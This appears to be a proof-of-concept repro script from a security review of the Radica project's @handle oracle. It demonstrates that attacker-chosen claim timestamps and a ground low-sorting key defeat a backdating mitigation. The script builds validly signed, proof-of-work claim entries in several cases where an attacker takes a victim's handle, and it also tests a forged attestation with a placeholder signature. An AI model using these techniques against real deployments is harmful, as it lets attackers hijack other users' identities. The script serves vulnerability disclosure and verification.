// Repro: TASK-060 oracle-attested @handles is defeated by attacker-chosen claim timestamps.
//
// Uses the REAL shared/handles.js (`planHandleAttestations`, `foldHandles`) and the REAL
// attester/src/core.js `verifyLogEntry`; all claim/attestation entries are valid v2 log entries
// (signature + 12-bit PoW) and the resulting log state is accepted by the REAL ui/src/wasm/log.wasm.
//
// Cases:
//  A. Oracle bootstrap / restart (attested.json lost, new deployment): attacker ts=1 beats a
//     legitimately claimed handle whose claim ts is recent. `firstSeen = min(claim.ts, now)` trusts ts.
//  B. Post-bootstrap fresh claim race: attacker publishes ts = victim.ts - 1 after seeing the
//     victim's entry; both are in the next poll; effectiveTs attacker < victim -> attacker attested.
//  C. Post-bootstrap equal ts: tie-break `owner+id` is attacker-grindable (attacker key < victim key).
//  D. Post-bootstrap control: attacker ts=1 in the same poll -> victim wins (only this case is mitigated).
//  E. Post-bootstrap, both claims older than MAX_SKEW: both clamp to seenAt, attacker key wins tie.
//  F. Defense-in-depth: foldHandles itself does not verify signatures/PoW; a forged `handle_attest`
//     entry from a trusted issuer author is trusted by the fold (verifyLogEntry and the contract reject it).
import {
  keypair,
  APP,
  ATTESTER_PK,
  HANDLE_ISSUERS,
  MAX_SKEW_MS,
  stateSlot,
  grind,
  logMsg2Of,
  POW_BITS,
  makeLogEntryV2,
  logStateBytes,
  logParams,
  validateState,
  WASM,
  saveArtifact,
  hex,
} from "./lib.mjs";
import {
  planHandleAttestations,
  foldHandles,
} from "/home/maciej/radica/shared/handles.js";
import { verifyLogEntry } from "/home/maciej/radica/attester/src/core.js";

const T = 1_700_000_000_000; // a past ms timestamp (2023-11) so update_state does not drop records as future-dated
const HANDLE = "alice";

function claimEntry(kp, ts) {
  return makeLogEntryV2(kp, "handles", { type: "handle_claim", handle: HANDLE }, ts, {
    id: stateSlot("handle_claim", ""),
  });
}
/** Generate a key whose pubkey hex sorts before `bound` (used for the attacker-controlled tie-break). */
function keyBefore(bound, start = 1) {
  for (let i = start; i < start + 100000; i++) {
    const seed = Buffer.alloc(32);
    seed.writeUInt32BE(i, 0);
    seed.writeUInt32BE(0xdeadbeef, 4);
    const kp = keypair(seed);
    if (kp.pkHex < bound) return kp;
  }
  throw new Error("could not grind a smaller key");
}
function signedAttestation(attesterKp, attBody, ts) {
  const id = stateSlot("handle_attest", attBody.owner);
  const body = JSON.stringify(attBody);
  const msgOf = logMsg2Of("handles", APP, attesterKp.pkHex, id, ts, body);
  const nonce = grind(msgOf, 0, POW_BITS);
  const sig = attesterKp.sign(msgOf(nonce));
  return { author: attesterKp.pkHex, id, ts, body, sig, v: 2, nonce };
}
const mapToObj = (m) => Object.fromEntries([...m.entries()].sort());
const sumFold = (r) => ({
  byHandle: mapToObj(r.byHandle),
  byPubkey: mapToObj(r.byPubkey),
  attested: [...r.attested].sort(),
});

const victim = keypair(Buffer.alloc(32, 0x11));
const attacker = keypair(Buffer.alloc(32, 0x22));
const attackerLow = keyBefore(victim.pkHex);

const evidence = {
  title: "Radica @handle oracle: attacker-chosen claim timestamps defeat the TASK-060 backdating mitigation",
  real_modules: {
    planner: "/home/maciej/radica/shared/handles.js planHandleAttestations",
    fold: "/home/maciej/radica/shared/handles.js foldHandles",
    verifier: "/home/maciej/radica/attester/src/core.js verifyLogEntry",
    wasm: WASM.log,
  },
  constants: { APP, ATTESTER_PK, HANDLE_ISSUERS, MAX_SKEW_MS, POW_BITS, HANDLE, T },
  keys: {
    victim: victim.pkHex,
    attacker: attacker.pkHex,
    attackerLow: attackerLow.pkHex,
    attackerLowBeforeVictim: attackerLow.pkHex < victim.pkHex,
  },
  cases: [],
};

function runCase(name, { entries, state, now, attesterKp, expect }) {
  const entriesOut = entries.map((e) => ({ author: e.author, id: e.id, ts: e.ts, body: e.body, sig: e.sig, v: e.v, nonce: e.nonce }));
  const plan = planHandleAttestations({ entries: entriesOut, attesterPk: attesterKp.pkHex, issuers: HANDLE_ISSUERS, state, now });
  // Publish the attestations the planner emits, signed by the attester key we control.
  const published = plan.toPublish.map((b) => signedAttestation(attesterKp, b, now + 1));
  // Wasm/contract acceptance of the full handles-log state (claims + attestations) when attesterKp is a real key.
  let wasm;
  if (attesterKp.pkHex === ATTESTER_PK) {
    wasm = { skipped: "attester key is the production bot key (not held); contract accepts any signed v2 entry with PoW" };
  } else {
    const params = Buffer.from(logParams("handles"), "utf8");
    const pre = validateState(WASM.log, params, logStateBytes(entriesOut));
    const post = validateState(WASM.log, params, logStateBytes([...entriesOut, ...published]));
    wasm = { claims_state_valid: pre.valid, claims_plus_attestation_state_valid: post.valid, pre_raw: pre.raw, post_raw: post.raw };
  }
  // Client fold over claims + the attestations the oracle would publish. Default HANDLE_ISSUERS when
  // the attester is the production key; [attesterKp] when it is our test key (the deployment key must be
  // in HANDLE_ISSUERS for clients to trust it, which is the production configuration).
  const foldEntries = [...entriesOut, ...published];
  const issuers = attesterKp.pkHex === ATTESTER_PK ? HANDLE_ISSUERS : [attesterKp.pkHex];
  const folded = foldHandles(foldEntries, issuers);
  const winner = folded.byHandle.get(HANDLE) ?? null;
  // Tier-2 client view before any attestation is seen (e.g. oracle down / attestation not propagated).
  const tier2 = foldHandles(entriesOut, []);
  const res = {
    name,
    state_before: state,
    now,
    entries: entriesOut,
    planner: { toPublish: plan.toPublish, nextState: plan.nextState },
    wasm,
    fold_after_oracle_attestation: sumFold(folded),
    handleOwnerAfterAttestation: winner,
    tier2_before_attestation: mapToObj(tier2.byHandle),
    verdict: {
      expected: expect,
      attackerWins: winner === attacker.pkHex || winner === attackerLow.pkHex,
      victimWins: winner === victim.pkHex,
    },
  };
  evidence.cases.push(res);
  return res;
}

// --- A. oracle bootstrap / restart: ts=1 wins over a legitimately claimed handle ---------------
const victimClaimA = claimEntry(victim, T);
const attackerClaimA = claimEntry(attacker, 1);
runCase("A_bootstrap_ts1", {
  entries: [attackerClaimA, victimClaimA],
  state: { bootstrapped: false, firstSeen: {} },
  now: T + 5_000,
  attesterKp: keypair(Buffer.alloc(32, 0xa1)),
  expect: "attacker wins (ts=1 trusted at bootstrap: firstSeen = min(claim.ts, now) = 1)",
});

// --- B. post-bootstrap fresh claim race: attacker ts = victim.ts - 1 -----------------------------
const victimClaimB = claimEntry(victim, T);
const attackerClaimB = claimEntry(attacker, T - 1);
runCase("B_post_bootstrap_ts_victim_minus_1", {
  entries: [attackerClaimB, victimClaimB],
  state: { bootstrapped: true, firstSeen: {} },
  now: T + 5_000,
  attesterKp: keypair(Buffer.alloc(32, 0xa2)),
  expect: "attacker wins: effectiveTs = T-1 (inside +/-10min window) < victim T; clamping only rejects ts < seenAt-10min",
});

// --- C. post-bootstrap equal ts, attacker-ground owner key wins the tie -------------------------
const victimClaimC = claimEntry(victim, T);
const attackerClaimC = claimEntry(attackerLow, T);
runCase("C_post_bootstrap_equal_ts_low_key", {
  entries: [attackerClaimC, victimClaimC],
  state: { bootstrapped: true, firstSeen: {} },
  now: T + 5_000,
  attesterKp: keypair(Buffer.alloc(32, 0xa3)),
  expect: "attackerLow wins the effectiveTs tie via sort key cmp(owner+id) (grindable key)",
});

// --- D. control: post-bootstrap ts=1 in the same poll is clamped and loses ----------------------
const victimClaimD = claimEntry(victim, T);
const attackerClaimD = claimEntry(attacker, 1);
runCase("D_control_post_bootstrap_ts1", {
  entries: [attackerClaimD, victimClaimD],
  state: { bootstrapped: true, firstSeen: {} },
  now: T + 5_000,
  attesterKp: keypair(Buffer.alloc(32, 0xa4)),
  expect: "victim wins (the only case TASK-060 clamping handles): ts=1 clamps to seenAt > victim.ts",
});

// --- E. both claims older than MAX_SKEW: both clamp to seenAt; grindable tie decides ------------
const victimClaimE = claimEntry(victim, T);
const attackerClaimE = claimEntry(attackerLow, 1);
runCase("E_post_bootstrap_stale_claims_tie", {
  entries: [attackerClaimE, victimClaimE],
  state: { bootstrapped: true, firstSeen: {} },
  now: T + MAX_SKEW_MS + 60_000,
  attesterKp: keypair(Buffer.alloc(32, 0xa5)),
  expect: "attackerLow wins: both clamp to seenAt and tie; attacker-controlled owner key breaks tie",
});

// --- F. production attester key path (DEFAULT HANDLE_ISSUERS, foldHandles does not verify sigs) --
// Same as B but with the real production attester pubkey. We cannot sign with it, so the attestation
// entry carries a placeholder signature: foldHandles ignores it, verifyLogEntry / the contract do not.
{
  const entries = [claimEntry(attacker, T - 1), claimEntry(victim, T)];
  const plan = planHandleAttestations({
    entries,
    attesterPk: ATTESTER_PK,
    issuers: HANDLE_ISSUERS,
    state: { bootstrapped: true, firstSeen: {} },
    now: T + 5_000,
  });
  const forgedAtt = {
    author: ATTESTER_PK,
    id: stateSlot("handle_attest", plan.toPublish[0]?.owner ?? attacker.pkHex),
    ts: T + 5_001,
    body: JSON.stringify(plan.toPublish[0]),
    sig: "00".repeat(64),
    v: 2,
    nonce: 0,
  };
  const folded = foldHandles([...entries, forgedAtt], HANDLE_ISSUERS);
  const reject = await verifyLogEntry("handles", APP, forgedAtt, `${forgedAtt.author}:${forgedAtt.id}`);
  evidence.caseF_default_issuers_unverified = {
    planner_toPublish: plan.toPublish,
    fold_byHandle_with_unverifiable_attestation: mapToObj(folded.byHandle),
    verifyLogEntry_accepts_attestation: reject,
    note:
      "foldHandles trusts the attestation's author field and claim_sig without checking sig/PoW. On the shipped paths " +
      "LogStore.take / attester verifyLogEntry verify entries first, and log-contract check rejects the forged entry, " +
      "so this is defense-in-depth only (no remote bypass found).",
  };
}

// --- answer the exact TASK-060 question ---------------------------------------------------------
evidence.summary = {
  bootstrap_ts1_still_exploitable: evidence.cases.find((c) => c.name === "A_bootstrap_ts1").verdict.attackerWins,
  post_bootstrap_ts1_same_poll: evidence.cases.find((c) => c.name === "D_control_post_bootstrap_ts1").verdict.victimWins
    ? "mitigated (victim wins)"
    : "NOT mitigated",
  post_bootstrap_in_window_backdate: evidence.cases.find((c) => c.name === "B_post_bootstrap_ts_victim_minus_1").verdict.attackerWins,
  post_bootstrap_equal_ts_tie: evidence.cases.find((c) => c.name === "C_post_bootstrap_equal_ts_low_key").verdict.attackerWins,
  post_bootstrap_stale_tie: evidence.cases.find((c) => c.name === "E_post_bootstrap_stale_claims_tie").verdict.attackerWins,
};
const out = saveArtifact("handles-oracle.json", evidence);
console.log(JSON.stringify({ out, summary: evidence.summary, keys: evidence.keys }, null, 2));
for (const c of evidence.cases) console.log(c.name, "=>", c.handleOwnerAfterAttestation === victim.pkHex ? "victim" : c.handleOwnerAfterAttestation === attacker.pkHex ? "attacker" : c.handleOwnerAfterAttestation === attackerLow.pkHex ? "attackerLow" : c.handleOwnerAfterAttestation, "| wasm:", JSON.stringify(c.wasm));
